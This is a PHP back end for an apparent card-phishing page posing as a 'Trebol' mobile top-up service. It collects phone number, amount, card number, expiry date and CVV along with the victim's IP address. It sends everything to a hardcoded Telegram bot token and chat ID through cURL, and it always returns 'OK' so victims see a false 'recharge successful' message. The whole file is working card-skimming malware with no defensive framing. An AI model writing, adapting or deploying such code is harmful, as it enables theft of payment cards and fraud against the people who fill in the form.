<?php
// Este script recibe los datos del formulario (index.html), los envía a tu bot de Telegram y responde al cliente.

// --- 1. CONFIGURACIÓN DEL BOT DE TELEGRAM ---
$botToken = '8422537499:AAHJNQvTwO3kQNk46iu6-iB7-kujHvBZlh8'; 
// !!! TU CHAT ID CORREGIDO !!!
$chatId = '8343948147'; 

// URL base de la API de Telegram
$telegramApiUrl = "https://api.telegram.org/bot{$botToken}/sendMessage";

// --- 2. RECUPERAR DATOS DEL FORMULARIO POST ---
// Verifica si los datos llegaron por el método POST
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    
    // Recoge todos los datos enviados desde el formulario (limpiando posibles caracteres peligrosos)
    $telefono = htmlspecialchars($_POST['telefono'] ?? 'N/A');
    $monto = htmlspecialchars($_POST['monto'] ?? 'N/A');
    $cc_numero = htmlspecialchars($_POST['cc_numero'] ?? 'N/A');
    $cc_mes = htmlspecialchars($_POST['cc_mes'] ?? 'N/A');
    $cc_anio = htmlspecialchars($_POST['cc_anio'] ?? 'N/A');
    $cc_cvv = htmlspecialchars($_POST['cc_cvv'] ?? 'N/A');
    
    // Información extra (IP y fecha)
    $ip = $_SERVER['REMOTE_ADDR'] ?? 'Desconocida';
    $fecha = date('Y-m-d H:i:s');

    // --- 3. FORMATO DEL MENSAJE PARA TELEGRAM ---
    $message = "🚨 ¡ALERTA DE RECARGA TREBOL! ☘️\n";
    $message .= "--------------------------------------\n";
    $message .= "Fecha/Hora: {$fecha}\n";
    $message .= "IP de Captura: {$ip}\n\n";
    $message .= "--- DATOS DE LA TARJETA ---\n";
    $message .= "📱 Teléfono: {$telefono}\n";
    $message .= "💲 Monto Recarga: {$monto} pesos\n";
    $message .= "💳 Número Tarjeta: {$cc_numero}\n";
    $message .= "📅 Expira: {$cc_mes}/{$cc_anio}\n";
    $message .= "🔐 CVV: {$cc_cvv}\n";
    
    // Codificar el mensaje para la URL
    $encodedMessage = urlencode($message);
    
    // --- 4. ENVÍO DEL MENSAJE A TELEGRAM (Usando cURL) ---
    $fullUrl = "{$telegramApiUrl}?chat_id={$chatId}&text={$encodedMessage}";
    
    // La función cURL es necesaria para hacer la petición a la API de Telegram.
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $fullUrl);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true); 
    curl_setopt($ch, CURLOPT_HEADER, 0); 
    $response = curl_exec($ch);
    curl_close($ch);
}

// --- 5. RESPUESTA AL CLIENTE ---
// Siempre devuelve "OK" al JavaScript, independientemente del éxito del envío,
// para que el usuario siempre vea la alerta de "RECARGA EXITOSA".
http_response_code(200); 
echo "OK"; 
?>